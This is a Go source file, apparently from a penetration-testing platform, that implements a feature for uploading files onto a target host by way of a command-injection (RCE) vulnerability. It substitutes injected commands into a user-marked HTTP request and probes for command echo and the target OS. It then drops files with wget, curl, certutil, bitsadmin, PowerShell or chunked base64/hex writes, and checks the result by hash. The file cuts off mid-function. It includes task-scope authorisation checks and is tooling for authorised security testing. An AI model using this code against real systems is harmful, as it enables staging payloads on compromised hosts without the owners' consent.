package server

import (
	"context"
	"crypto/md5"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/chu0119/pojun/db"
)

// 命令执行上传文件（cmd upload）
//
// 使用场景：目标存在命令执行漏洞（如命令马 / RCE 参数），但无法直接通过上传接口
// 传文件。用户在原始 HTTP 请求包中用标记（默认 {{cmd}}）框出命令执行点，并填写
// 远程保存路径与待上传文件；工具通过反复发送被标记替换为命令的请求，把文件传到
// 目标主机。支持两类方案：
//   - 远程下载：需要用户提供目标可访问的 download_url；下载前先从目标侧做连通性
//     探测（按方法使用对应下载工具/系统能力），不可达则跳过该方案；
//   - 内联写入：无需目标出网，通过 echo/printf + base64 / 十六进制 / certutil /
//     PowerShell / python / php 分片写入（对 exe 等二进制同样有效）。
//
// 自动模式下会先探测命令回显与目标系统，再按文件大小选择顺序尝试并在回显可用时
// 通过 SHA-256/MD5/文件大小校验落盘结果，失败自动降级到下一方案。
//
// Pojun 适配：所有请求必须带任务上下文（task_id / agent RunInfo.TaskID），发出前
// 硬校验请求目标主机在本任务授权 scope 内（fail-closed，越界记 scope_violations）；
// 远程下载地址同样校验，仅额外放行平台自身文件下载服务的对外地址；出站走平台
// 出口代理（recording proxy / 代理池 / 全局代理）。

const (
	cmdUploadDefaultMarker    = "{{cmd}}"
	cmdUploadDefaultTimeoutMs = 15000
	cmdUploadDefaultChunkSize = 1200
	cmdUploadMinChunkSize     = 64
	cmdUploadMaxChunkSize     = 4000
	cmdUploadInlineSmallLimit = 8 * 1024
	cmdUploadMaxRemotePathLen = 1024
	cmdUploadDefaultVerify    = true
	cmdUploadDefaultCleanup   = true
	cmdUploadDefaultInsecure  = true
	cmdUploadDefaultUseProxy  = true
	cmdUploadMaxResponseBytes = 2 << 20
)

type cmdUploadMethodSpec struct {
	Name        string `json:"name"`
	Label       string `json:"label"`
	OS          string `json:"os"` // linux | windows | any
	Download    bool   `json:"download"`
	Description string `json:"description,omitempty"`
}

var cmdUploadMethodSpecs = []cmdUploadMethodSpec{
	{Name: "auto", Label: "自动选择（推荐）", OS: "any", Description: "先探测回显与系统，小文件优先内联写入、大文件优先远程下载（需提供下载地址），失败自动降级"},
	{Name: "wget", Label: "wget 下载（Linux）", OS: "linux", Download: true, Description: "先探测连通性，再用 wget 下载到目标路径"},
	{Name: "curl", Label: "curl 下载", OS: "any", Download: true, Description: "先探测连通性，再用 curl 下载到目标路径"},
	{Name: "busybox_wget", Label: "busybox wget 下载（Linux）", OS: "linux", Download: true, Description: "适合 Alpine / 嵌入式目标"},
	{Name: "powershell", Label: "PowerShell 下载（Windows）", OS: "windows", Download: true, Description: "Invoke-WebRequest 下载"},
	{Name: "certutil", Label: "certutil 下载（Windows）", OS: "windows", Download: true, Description: "certutil -urlcache -split -f 下载"},
	{Name: "bitsadmin", Label: "bitsadmin 下载（Windows）", OS: "windows", Download: true, Description: "BITS 后台传输下载"},
	{Name: "python_download", Label: "Python 下载", OS: "any", Download: true, Description: "urllib.request.urlretrieve 下载"},
	{Name: "php_download", Label: "PHP 下载", OS: "any", Download: true, Description: "file_get_contents 下载"},
	{Name: "echo_base64", Label: "echo/printf 写入 base64（Linux）", OS: "linux", Description: "无需目标出网；分片写入 base64 临时文件后 base64 -d 解码"},
	{Name: "printf_hex", Label: "printf 十六进制/八进制写入（Linux）", OS: "linux", Description: "纯 shell 内建 printf 分片写入，不依赖 base64 等外部命令"},
	{Name: "certutil_base64", Label: "echo + certutil 解码写入（Windows）", OS: "windows", Description: "无需目标出网；分片 echo base64 到临时文件后 certutil -decode"},
	{Name: "powershell_base64", Label: "echo + PowerShell 解码写入（Windows）", OS: "windows", Description: "无需目标出网；分片 echo base64 后 PowerShell 解码落盘"},
	{Name: "python_base64", Label: "Python 分片写入", OS: "any", Description: "python3/python -c base64 分片追加写入"},
	{Name: "php_base64", Label: "PHP 分片写入", OS: "any", Description: "php -r base64 分片追加写入"},
}

func cmdUploadFindSpec(name string) (cmdUploadMethodSpec, bool) {
	for _, m := range cmdUploadMethodSpecs {
		if m.Name == name {
			return m, true
		}
	}
	return cmdUploadMethodSpec{}, false
}

func cmdUploadMethodSupportedForOS(m cmdUploadMethodSpec, osName string) bool {
	return m.OS == "any" || m.OS == osName
}

func cmdUploadMethodNames(osName string) []string {
	var out []string
	for _, m := range cmdUploadMethodSpecs {
		if cmdUploadMethodSupportedForOS(m, osName) {
			out = append(out, m.Name)
		}
	}
	return out
}

type cmdUploadOptions struct {
	TaskID             int64
	RawRequest         string
	Scheme             string
	Marker             string
	Encoding           string
	DownloadURL        string
	RemotePath         string
	FileName           string
	Data               []byte
	OS                 string
	Method             string
	TimeoutMs          int
	ChunkSize          int
	InsecureSkipVerify bool
	UseProxy           bool
	Verify             bool
	Cleanup            bool
}

func cmdUploadDefaultOptions() cmdUploadOptions {
	return cmdUploadOptions{
		Scheme:             "http",
		Marker:             cmdUploadDefaultMarker,
		Encoding:           "auto",
		OS:                 "auto",
		Method:             "auto",
		TimeoutMs:          cmdUploadDefaultTimeoutMs,
		ChunkSize:          cmdUploadDefaultChunkSize,
		InsecureSkipVerify: cmdUploadDefaultInsecure,
		UseProxy:           cmdUploadDefaultUseProxy,
		Verify:             cmdUploadDefaultVerify,
		Cleanup:            cmdUploadDefaultCleanup,
	}
}

type cmdUploadStep struct {
	Title   string `json:"title"`
	Command string `json:"command,omitempty"`
	Status  string `json:"status"` // ok | failed | info
	Detail  string `json:"detail,omitempty"`
}

type cmdUploadResult struct {
	Success     bool             `json:"success"`
	Verified    bool             `json:"verified"`
	Method      string           `json:"method,omitempty"`
	OS          string           `json:"os,omitempty"`
	EchoCapable bool             `json:"echo_capable"`
	RemotePath  string           `json:"remote_path"`
	FileName    string           `json:"file_name,omitempty"`
	FileSize    int64            `json:"file_size"`
	SHA256      string           `json:"sha256,omitempty"`
	MD5         string           `json:"md5,omitempty"`
	DownloadURL string           `json:"download_url,omitempty"`
	Message     string           `json:"message,omitempty"`
	Error       string           `json:"error,omitempty"`
	Steps       []cmdUploadStep  `json:"steps"`
	Warnings    []string         `json:"warnings,omitempty"`
	Timing      map[string]int64 `json:"timing_ms,omitempty"`
}

// cmdUploadProgress 用于异步任务实时汇报进度与日志行。
type cmdUploadProgress func(phase string, current, total int, logLine string)

// ---------------------------------------------------------------------------
// 原始 HTTP 请求包解析与命令注入点替换
// ---------------------------------------------------------------------------

type cmdUploadTemplate struct {
	method       string
	urlTemplate  string
	headers      map[string]string
	bodyTemplate string
	marker       string
	encoding     string // raw | query | path | json
}

type cmdUploadHTTPRequest struct {
	Method             string
	URL                string
	Headers            map[string]string
	Body               string
	TimeoutMs          int
	InsecureSkipVerify bool
	UseProxy           bool
}

type cmdUploadHTTPResponse struct {
	Status int
	Body   string
	Error  string
}

func cmdUploadRandHex(nBytes int) string {
	buf := make([]byte, nBytes)
	if _, err := rand.Read(buf); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(buf)
}

func cmdUploadGetHeader(headers map[string]string, name string) string {
	for k, v := range headers {
		if strings.EqualFold(k, name) {
			return v
		}
	}
	return ""
}

func cmdUploadHeaderKey(headers map[string]string, name string) (string, bool) {
	for k := range headers {
		if strings.EqualFold(k, name) {
			return k, true
		}
	}
	return "", false
}

func cmdUploadValidateMethod(method string) error {
	switch method {
	case "GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS":
		return nil
	default:
		return fmt.Errorf("不支持的 HTTP 方法: %s", method)
	}
}

func parseCmdUploadTemplate(raw, scheme, marker, encoding string) (*cmdUploadTemplate, error) {
	if strings.TrimSpace(raw) == "" {
		return nil, errors.New("请求数据包不能为空")
	}
	if marker == "" {
		marker = cmdUploadDefaultMarker
	}
	if len(marker) > 128 || strings.ContainsAny(marker, "\r\n\x00") {
		return nil, errors.New("命令执行点标记无效（不能包含换行/NUL，长度不超过 128）")
	}
	raw = strings.ReplaceAll(raw, "\r\n", "\n")
	raw = strings.TrimLeft(raw, "\n")
	head := raw
	body := ""
	if idx := strings.Index(raw, "\n\n"); idx >= 0 {
		head = raw[:idx]
		body = raw[idx+2:]
	}
	lines := strings.Split(head, "\n")
	if len(lines) == 0 {
		return nil, errors.New("请求数据包为空")
	}
	reqLine := strings.TrimSpace(lines[0])
	parts := strings.Fields(reqLine)
	if len(parts) < 2 || len(parts) > 3 {
		return nil, errors.New("请求首行格式应为: METHOD /path HTTP/1.1")
	}
	method := strings.ToUpper(parts[0])
	if err := cmdUploadValidateMethod(method); err != nil {
		return nil, err
	}
	target := parts[1]
	if len(parts) == 3 && !strings.HasPrefix(strings.ToUpper(parts[2]), "HTTP/") {
		return nil, errors.New("请求首行 HTTP 版本无效")
	}
	headers := map[string]string{}
	for _, rawLine := range lines[1:] {
		line := strings.TrimRight(rawLine, "\r")
		if strings.TrimSpace(line) == "" {
			continue
		}
		if line[0] == ' ' || line[0] == '\t' {
			continue // 忽略折叠头
		}
		colon := strings.Index(line, ":")
		if colon <= 0 {
			return nil, fmt.Errorf("请求头格式无效: %s", line)
		}
		name := strings.TrimSpace(line[:colon])
		value := strings.TrimSpace(line[colon+1:])
		if existing, ok := cmdUploadHeaderKey(headers, name); ok {
			sep := ", "
			if strings.EqualFold(name, "cookie") {
				sep = "; "
			}
			headers[existing] = headers[existing] + sep + value
		} else {
			headers[name] = value
		}
	}
	scheme = strings.ToLower(strings.TrimSpace(scheme))
	if scheme == "" {
		scheme = "http"
	}
	if scheme != "http" && scheme != "https" {
		return nil, errors.New("scheme 仅支持 http / https")
	}
	var fullURL string
	lowerTarget := strings.ToLower(target)
	if strings.HasPrefix(lowerTarget, "http://") || strings.HasPrefix(lowerTarget, "https://") {
		fullURL = target
	} else {
		host := strings.TrimSpace(cmdUploadGetHeader(headers, "Host"))
		if host == "" {
			return nil, errors.New("请求包缺少 Host 请求头，或请求行需使用绝对 URL")
		}
		if !strings.HasPrefix(target, "/") {
			return nil, errors.New("请求行路径需以 / 开头")
		}
		fullURL = scheme + "://" + host + target
	}
	// 校验模板 URL（用安全占位替换标记，避免 {{cmd}} 中的字符影响解析）
	tryURL := strings.ReplaceAll(fullURL, marker, "x")
	u, err := url.Parse(tryURL)
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return nil, fmt.Errorf("无法解析请求目标 URL（请检查 Host 请求头或请求行）")
	}
	inTarget := strings.Contains(target, marker)
	inBody := strings.Contains(body, marker)
	inHeader := false
	for _, v := range headers {
		if strings.Contains(v, marker) {
			inHeader = true
			break
		}
	}
	if !inTarget && !inBody && !inHeader {
		return nil, fmt.Errorf("请求包中未找到命令执行点标记 %s（请用该标记包住命令执行位置，例如 cmd=%s）", marker, marker)
	}
	location := func() string {
		if inTarget {
			pos := strings.Index(target, marker)
			if q := strings.Index(target, "?"); q >= 0 && pos > q {
				return "query"
			}
			return "path"
		}
		if inBody {
			ctype := strings.ToLower(cmdUploadGetHeader(headers, "Content-Type"))
			trimmed := strings.TrimSpace(body)
			if strings.Contains(ctype, "json") || strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
				return "json"
			}
			if strings.Contains(ctype, "application/x-www-form-urlencoded") {
				return "query"
			}
			if !strings.Contains(ctype, "multipart/form-data") && strings.Contains(body, "=") && !strings.HasPrefix(trimmed, "{") {
				return "query"
			}
			return "raw"
		}
		return "raw"
	}
	encMode := strings.ToLower(strings.TrimSpace(encoding))
	if encMode == "" {
		encMode = "auto"
	}
	var resolved string
	switch encMode {
	case "auto":
		resolved = location()
	case "url", "form", "query":
		if location() == "path" {
			resolved = "path"
		} else {
			resolved = "query"
		}
	case "raw":
		resolved = "raw"
	case "json":
		resolved = "json"
	default:
		return nil, errors.New("encoding 仅支持 auto / url / raw / json")
	}
	return &cmdUploadTemplate{
		method:       method,
		urlTemplate:  fullURL,
		headers:      headers,
		bodyTemplate: body,
		marker:       marker,
		encoding:     resolved,
	}, nil
}

func encodeCmdUploadCommand(command, encoding string) string {
	switch encoding {
	case "query":
		return url.QueryEscape(command)
	case "path":
		return url.PathEscape(command)
	case "json":
		b, err := json.Marshal(command)
		if err == nil && len(b) >= 2 {
			return string(b[1 : len(b)-1])
		}
		return command
	default:
		return command
	}
}

func (t *cmdUploadTemplate) render(command string, opts cmdUploadOptions) cmdUploadHTTPRequest {
	encoded := encodeCmdUploadCommand(command, t.encoding)
	urlStr := t.urlTemplate
	if strings.Contains(urlStr, t.marker) {
		urlStr = strings.ReplaceAll(urlStr, t.marker, encoded)
	}
	headers := make(map[string]string, len(t.headers))
	for k, v := range t.headers {
		if strings.Contains(v, t.marker) {
			v = strings.ReplaceAll(v, t.marker, encoded)
		}
		headers[k] = v
	}
	body := t.bodyTemplate
	if strings.Contains(body, t.marker) {
		body = strings.ReplaceAll(body, t.marker, encoded)
	}
	return cmdUploadHTTPRequest{
		Method:             t.method,
		URL:                urlStr,
		Headers:            headers,
		Body:               body,
		TimeoutMs:          opts.TimeoutMs,
		InsecureSkipVerify: opts.InsecureSkipVerify,
		UseProxy:           opts.UseProxy,
	}
}

// ---------------------------------------------------------------------------
// 参数校验
// ---------------------------------------------------------------------------

func cmdUploadSafeFileName(name string) string {
	name = strings.TrimSpace(strings.ReplaceAll(name, "\\", "/"))
	if idx := strings.LastIndex(name, "/"); idx >= 0 {
		name = name[idx+1:]
	}
	name = strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f || strings.ContainsRune(`/\:*?"<>|`, r) {
			return '_'
		}
		return r
	}, name)
	if name == "" || name == "." || name == ".." {
		name = "file.bin"
	}
	runes := []rune(name)
	if len(runes) > 128 {
		name = string(runes[len(runes)-128:])
	}
	return name
}

func normalizeCmdUploadOptions(opts cmdUploadOptions) (cmdUploadOptions, error) {
	opts.RawRequest = strings.TrimSpace(opts.RawRequest)
	if opts.RawRequest == "" {
		return opts, errors.New("请求数据包不能为空")
	}
	if opts.Marker == "" {
		opts.Marker = cmdUploadDefaultMarker
	}
	if strings.ContainsAny(opts.Marker, "\r\n\x00") || len(opts.Marker) > 128 {
		return opts, errors.New("命令执行点标记无效")
	}
	if opts.Scheme == "" {
		opts.Scheme = "http"
	}
	opts.Scheme = strings.ToLower(strings.TrimSpace(opts.Scheme))
	if opts.Encoding == "" {
		opts.Encoding = "auto"
	}
	opts.Encoding = strings.ToLower(strings.TrimSpace(opts.Encoding))
	opts.RemotePath = strings.TrimSpace(opts.RemotePath)
	if opts.RemotePath == "" {
		return opts, errors.New("远程保存路径不能为空")
	}
	if len(opts.RemotePath) > cmdUploadMaxRemotePathLen {
		return opts, fmt.Errorf("远程保存路径过长（最多 %d 字符）", cmdUploadMaxRemotePathLen)
	}
	if strings.ContainsAny(opts.RemotePath, "\r\n\x00\"") {
		return opts, errors.New("远程保存路径不能包含换行/NUL/双引号")
	}
	if strings.HasPrefix(opts.RemotePath, "-") {
		return opts, errors.New("远程保存路径不能以 - 开头")
	}
	if len(opts.Data) == 0 {
		return opts, errors.New("待上传文件不能为空")
	}
	opts.FileName = cmdUploadSafeFileName(opts.FileName)
	opts.DownloadURL = strings.TrimSpace(opts.DownloadURL)
	if opts.DownloadURL != "" {
		if strings.ContainsAny(opts.DownloadURL, " \t\r\n\x00\"'") {
			return opts, errors.New("远程下载地址不能包含空白、引号或控制字符")
		}
		u, err := url.Parse(opts.DownloadURL)
		if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
			return opts, errors.New("远程下载地址必须是完整的 http/https URL")
		}
	}
	opts.OS = strings.ToLower(strings.TrimSpace(opts.OS))
	if opts.OS == "" || opts.OS == "auto" {
		opts.OS = "auto"
	} else if opts.OS != "linux" && opts.OS != "windows" {
		return opts, errors.New("目标系统仅支持 auto / linux / windows")
	}
	opts.Method = strings.ToLower(strings.TrimSpace(opts.Method))
	if opts.Method == "" {
		opts.Method = "auto"
	}
	spec, ok := cmdUploadFindSpec(opts.Method)
	if !ok {
		return opts, fmt.Errorf("未知上传方案: %s", opts.Method)
	}
	if spec.Download && opts.DownloadURL == "" {
		return opts, fmt.Errorf("方案 %s 属于远程下载，需要先提供远程下载地址（download_url）", opts.Method)
	}
	if opts.TimeoutMs <= 0 {
		opts.TimeoutMs = cmdUploadDefaultTimeoutMs
	}
	if opts.TimeoutMs < 1000 {
		opts.TimeoutMs = 1000
	}
	if opts.TimeoutMs > 300000 {
		opts.TimeoutMs = 300000
	}
	if opts.ChunkSize <= 0 {
		opts.ChunkSize = cmdUploadDefaultChunkSize
	}
	if opts.ChunkSize < cmdUploadMinChunkSize {
		opts.ChunkSize = cmdUploadMinChunkSize
	}
	if opts.ChunkSize > cmdUploadMaxChunkSize {
		opts.ChunkSize = cmdUploadMaxChunkSize
	}
	return opts, nil
}

func validateCmdUploadRequest(opts cmdUploadOptions) (cmdUploadOptions, *cmdUploadTemplate, error) {
	normalized, err := normalizeCmdUploadOptions(opts)
	if err != nil {
		return opts, nil, err
	}
	tpl, err := parseCmdUploadTemplate(normalized.RawRequest, normalized.Scheme, normalized.Marker, normalized.Encoding)
	if err != nil {
		return normalized, nil, err
	}
	return normalized, tpl, nil
}

// ---------------------------------------------------------------------------
// 任务上下文 / scope 硬校验（fail-closed）
// ---------------------------------------------------------------------------

// cmdUploadTaskCheck requires an existing, non-terminal task. Every upload is
// bound to a task so the target and download URL can be checked against scope.
func (s *Server) cmdUploadTaskCheck(taskID int64) error {
	if taskID <= 0 {
		return errors.New("命令上传需要任务上下文（task_id）：用于校验请求目标与下载地址在本任务授权 scope 内")
	}
	if s == nil || s.m == nil || s.m.pg == nil || s.m.Assets() == nil {
		return errors.New("数据库/资产库未初始化，无法校验任务与 scope")
	}
	pt, err := s.m.pg.GetTask(taskID)
	if err != nil || pt == nil {
		return fmt.Errorf("任务 %d 不存在", taskID)
	}
	if db.IsTerminal(pt.Status) {
		return fmt.Errorf("任务 %d 已结束，不能执行命令上传", taskID)
	}
	return nil
}

// isPlatformFileServerHost reports whether host is one of the platform file
// download server's advertised/detected addresses (or loopback). The download
// URL is fetched by the target from the platform itself, so these hosts are an
// explicit allowlisted exception to the task scope check.
func (s *Server) isPlatformFileServerHost(host string) bool {
	h := strings.ToLower(strings.Trim(strings.TrimSpace(host), "[]"))
	switch h {
	case "127.0.0.1", "localhost", "::1":
		return true
	}
	if h == "" {
		return false
	}
	cfg := s.fileServerConfigFromDB()
	for _, cand := range fileServerHosts(cfg) {
		if strings.ToLower(strings.Trim(strings.TrimSpace(cand), "[]")) == h {
			return true
		}
	}
	return false
}

// cmdUploadScopeCheck enforces the task's approved scope for the raw request
// target URL (role="target") or the download_url (role="download"). Lookup
// errors fail closed and unauthorized hosts are recorded in scope_violations;
// legacy tasks with no explicit scope rows stay compatible (hasScope=false).
func (s *Server) cmdUploadScopeCheck(taskID int64, rawURL, role string) error {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Hostname() == "" {
		return fmt.Errorf("%s 地址无法解析主机名", role)
	}
	host := u.Hostname()
	if s == nil || s.m == nil || s.m.Assets() == nil {
		return errors.New("资产库未初始化，无法校验目标是否在授权范围内")
	}
	as := s.m.Assets()
	allowed, hasScope, err := as.ScopeAllowsHost(taskID, host)
	if err != nil {
		as.RecordScopeViolationBestEffort(taskID, db.ScopeViolationHTTP, host, 0, "cmd_upload scope 读取失败，请求未发出")
		return fmt.Errorf("无法校验 %s 主机 %s 是否在授权范围内（%v）：请求未发出", role, host, err)
	}
	if !hasScope || allowed {
		return nil
	}
	if role == "download" && s.isPlatformFileServerHost(host) {
		return nil
	}
	as.RecordScopeViolationBestEffort(taskID, db.ScopeViolationHTTP, host, 0, "cmd_upload "+role+" 不在本任务已批准范围，请求未发出")
	return fmt.Errorf("[scope_blocked] %s 主机 %s 不在本任务 scope 内：请求未发出。请先由运营者把该主机加入本任务范围，再重试。", role, host)
}

// cmdUploadPrecheck validates options plus task context and scope. REST calls it
// synchronously to return 400 before creating a job; the engine re-checks.
func (s *Server) cmdUploadPrecheck(opts cmdUploadOptions) error {
	normalized, tpl, err := validateCmdUploadRequest(opts)
	if err != nil {
		return err
	}
	if err := s.cmdUploadTaskCheck(normalized.TaskID); err != nil {
		return err
	}
	probe := tpl.render("id", normalized)
	if err := s.cmdUploadScopeCheck(normalized.TaskID, probe.URL, "target"); err != nil {
		return err
	}
	if normalized.DownloadURL != "" {
		if err := s.cmdUploadScopeCheck(normalized.TaskID, normalized.DownloadURL, "download"); err != nil {
			return err
		}
	}
	return nil
}

// ---------------------------------------------------------------------------
// HTTP 发送（平台出口代理 + 可忽略 TLS 证书 + 不跟随重定向）
// ---------------------------------------------------------------------------

func (s *Server) cmdUploadTransport(opts cmdUploadOptions) *http.Transport {
	var tr *http.Transport
	if opts.UseProxy && s != nil && s.m != nil {
		tr = proxyTransport(s.m.ProxyAddr(), s.m.ProxyCACert())
	}
	if tr == nil {
		tr = &http.Transport{}
	}
	if opts.InsecureSkipVerify {
		if tr.TLSClientConfig == nil {
			tr.TLSClientConfig = &tls.Config{}
		}
		tr.TLSClientConfig.InsecureSkipVerify = true
	}
	return tr
}

func cmdUploadClampTimeoutMs(ms int) int {
	if ms < 1000 {
		return 1000
	}
	if ms > 300000 {
		return 300000
	}
	return ms
}

func (s *Server) cmdUploadSend(ctx context.Context, client *http.Client, in cmdUploadHTTPRequest) cmdUploadHTTPResponse {
	timeout := time.Duration(cmdUploadClampTimeoutMs(in.TimeoutMs)) * time.Millisecond
	rctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	var bodyReader io.Reader
	if in.Body != "" {
		bodyReader = strings.NewReader(in.Body)
	}
	req, err := http.NewRequestWithContext(rctx, in.Method, in.URL, bodyReader)
	if err != nil {
		return cmdUploadHTTPResponse{Error: err.Error()}
	}
	for k, v := range in.Headers {
		if strings.EqualFold(k, "Host") {
			req.Host = v
			continue
		}
		if strings.EqualFold(k, "Content-Length") || strings.EqualFold(k, "Transfer-Encoding") {
			continue
		}
		req.Header.Set(k, v)
	}
	resp, err := client.Do(req)
	if err != nil {
		return cmdUploadHTTPResponse{Error: err.Error()}
	}
	defer resp.Body.Close()
	data, rerr := io.ReadAll(io.LimitReader(resp.Body, cmdUploadMaxResponseBytes+1))
	if len(data) > cmdUploadMaxResponseBytes {
		data = data[:cmdUploadMaxResponseBytes]
	}
	if rerr != nil {
		return cmdUploadHTTPResponse{Status: resp.StatusCode, Body: string(data), Error: rerr.Error()}
	}
	return cmdUploadHTTPResponse{Status: resp.StatusCode, Body: string(data)}
}

// ---------------------------------------------------------------------------
// 命令执行上传引擎
// ---------------------------------------------------------------------------

type cmdUploadEngine struct {
	srv         *Server
	opts        cmdUploadOptions
	tpl         *cmdUploadTemplate
	client      *http.Client
	transport   *http.Transport
	echoCapable bool
	os          string
	sha256Hex   string
	md5Hex      string
	size        int64
	steps       []cmdUploadStep
	warnings    []string
	progress    cmdUploadProgress
	lastFailure string
}

func cmdUploadSHA256Hex(data []byte) string {
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:])
}

func cmdUploadMD5Hex(data []byte) string {
	sum := md5.Sum(data)
	return hex.EncodeToString(sum[:])
}

func (e *cmdUploadEngine) report(phase string, current, total int, line string) {
	if e.progress != nil {
		e.progress(phase, current, total, line)
	}
}

func (e *cmdUploadEngine) addStep(title, command, status, detail string) {
	if len(command) > 600 {
		command = command[:600] + "…(截断)"
	}
	if len(detail) > 500 {
		detail = detail[:500] + "…"
	}
	step := cmdUploadStep{Title: title, Command: command, Status: status, Detail: detail}
	e.steps = append(e.steps, step)
	line := fmt.Sprintf("[%s] %s", status, title)
	if detail != "" {
		line += "：" + detail
	}
	e.report("", 0, 0, line)
	if status == "failed" {
		if detail != "" {
			e.lastFailure = title + ": " + detail
		} else {
			e.lastFailure = title
		}
	}
}

func (e *cmdUploadEngine) sendCommand(ctx context.Context, command string) (string, int, error) {
	if err := ctx.Err(); err != nil {
		return "", 0, err
	}
	if strings.ContainsAny(command, "\r\n\x00") {
		return "", 0, errors.New("生成的命令包含非法换行/NUL")
	}
	in := e.tpl.render(command, e.opts)
	resp := e.srv.cmdUploadSend(ctx, e.client, in)
	if resp.Error != "" {
		if ctxErr := ctx.Err(); ctxErr != nil {
			return "", resp.Status, ctxErr
		}
		return "", resp.Status, errors.New(resp.Error)
	}
	return resp.Body, resp.Status, nil
}

func (e *cmdUploadEngine) probeEcho(ctx context.Context) (bool, error) {
	nonce := "pojun" + cmdUploadRandHex(5)
	cmd := "echo " + nonce
	body, status, err := e.sendCommand(ctx, cmd)
	if err != nil {
		e.addStep("探测命令回显", cmd, "failed", err.Error())
		return false, err
	}
	capable := strings.Contains(body, nonce)
	detail := fmt.Sprintf("HTTP %d，响应中%s命令输出", status, map[bool]string{true: "包含", false: "未包含"}[capable])
	e.addStep("探测命令回显", cmd, map[bool]string{true: "ok", false: "info"}[capable], detail)
	return capable, nil
}

func (e *cmdUploadEngine) detectOS(ctx context.Context) string {
	if e.opts.OS != "" && e.opts.OS != "auto" {
		return e.opts.OS
	}
	if e.echoCapable {
		if body, _, err := e.sendCommand(ctx, "uname -s"); err == nil {
			low := strings.ToLower(body)
			for _, kw := range []string{"linux", "darwin", "freebsd", "openbsd", "netbsd", "sunos"} {
				if strings.Contains(low, kw) {
					e.addStep("识别目标系统", "uname -s", "ok", "Linux/Unix")
					return "linux"
				}
			}
		}
		if body, _, err := e.sendCommand(ctx, "ver"); err == nil {
			low := strings.ToLower(body)
			if strings.Contains(low, "windows") || strings.Contains(low, "microsoft") {
				e.addStep("识别目标系统", "ver", "ok", "Windows")
				return "windows"
			}
		}
		e.addStep("识别目标系统", "uname -s / ver", "info", "未识别出系统类型，默认按 Linux 处理")
		return "linux"
	}
	e.addStep("识别目标系统", "", "info", "目标命令无回显，无法自动识别系统，默认按 Linux 处理")
	return "linux"
}

var cmdUploadSizeTokenReCache sync.Map // size string -> *regexp.Regexp

func cmdUploadResponseHasSize(body string, size int64) bool {
	if size <= 0 {
		return false
	}
	key := strconv.FormatInt(size, 10)
	var re *regexp.Regexp
	if v, ok := cmdUploadSizeTokenReCache.Load(key); ok {
		re = v.(*regexp.Regexp)
	} else {
		re = regexp.MustCompile(`(?:^|[^0-9])` + key + `(?:[^0-9]|$)`)
		cmdUploadSizeTokenReCache.Store(key, re)
	}
	return re.MatchString(body)
}

func (e *cmdUploadEngine) verifyRemote(ctx context.Context) (bool, string) {
	if !e.echoCapable {
		return false, "目标命令无回显，无法自动校验"
	}
	path := e.opts.RemotePath
	if e.os == "windows" {
		hashCmd := `certutil -hashfile "` + path + `" SHA256`
		body, status, err := e.sendCommand(ctx, hashCmd)
		if err == nil {
			normalized := strings.ToLower(strings.Join(strings.Fields(body), ""))
			if strings.Contains(normalized, e.sha256Hex) {
				return true, "SHA-256 校验通过"
			}
		}
		sizeCmd := `for %I in ("` + path + `") do @echo %~zI`
		body, status, err = e.sendCommand(ctx, sizeCmd)
		if err == nil && cmdUploadResponseHasSize(body, e.size) {
			return true, fmt.Sprintf("文件大小校验通过（%d 字节）", e.size)
		}
		detail := "未在响应中找到期望的 SHA-256/文件大小"
		if err != nil {
			detail += "；" + err.Error()
		} else if strings.TrimSpace(body) != "" {
			detail += "；响应: " + cmdUploadTruncate(strings.TrimSpace(body), 160, status)
		}
		return false, detail
	}
	verifyCmd := `sha256sum ` + cmdUploadShQuote(path) + ` 2>/dev/null || md5sum ` + cmdUploadShQuote(path) +
		` 2>/dev/null || wc -c < ` + cmdUploadShQuote(path) + ` 2>/dev/null`
	body, status, err := e.sendCommand(ctx, verifyCmd)
	if err != nil {
		return false, "校验命令发送失败: " + err.Error()
	}
	low := strings.ToLower(body)
	if strings.Contains(low, e.sha256Hex) {
		return true, "SHA-256 校验通过"
	}
	if strings.Contains(low, e.md5Hex) {
		return true, "MD5 校验通过"
	}
	if cmdUploadResponseHasSize(body, e.size) {
		return true, fmt.Sprintf("文件大小校验通过（%d 字节）", e.size)
	}
	detail := "未在响应中找到期望的 SHA-256/MD5/文件大小"
	if strings.TrimSpace(body) != "" {
		detail += "；响应: " + cmdUploadTruncate(strings.TrimSpace(body), 160, status)
	}
	return false, detail
}

func cmdUploadTruncate(s string, max int, status int) string {
	s = strings.ReplaceAll(strings.ReplaceAll(s, "\r", " "), "\n", " ")
	if max > 0 && len([]rune(s)) > max {
		s = string([]rune(s)[:max]) + "…"
	}
	if status > 0 && status != 200 {
		s = fmt.Sprintf("HTTP %d %s", status, s)
	}
	return s
}

// ---------------------------------------------------------------------------
// 字符串/引号辅助
// ---------------------------------------------------------------------------

func cmdUploadShQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func cmdUploadPSQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

func cmdUploadWinQuote(s string) string {
	return `"` + s + `"`
}

func cmdUploadURLHostPort(rawURL string) (string, int, error) {
	u, err := url.Parse(rawURL)
	if err != nil || u.Hostname() == "" {
		return "", 0, errors.New("远程下载地址无效")
	}
	port := 80
	if strings.EqualFold(u.Scheme, "https") {
		port = 443
	}
	if p := u.Port(); p != "" {
		n, err := strconv.Atoi(p)
		if err != nil || n <= 0 || n > 65535 {
			return "", 0, errors.New("远程下载地址端口无效")
		}
		port = n
	}
	return u.Hostname(), port, nil
}

// ---------------------------------------------------------------------------
// 远程下载方案
// ---------------------------------------------------------------------------

func cmdUploadPSNetCheck(host string, port int) string {
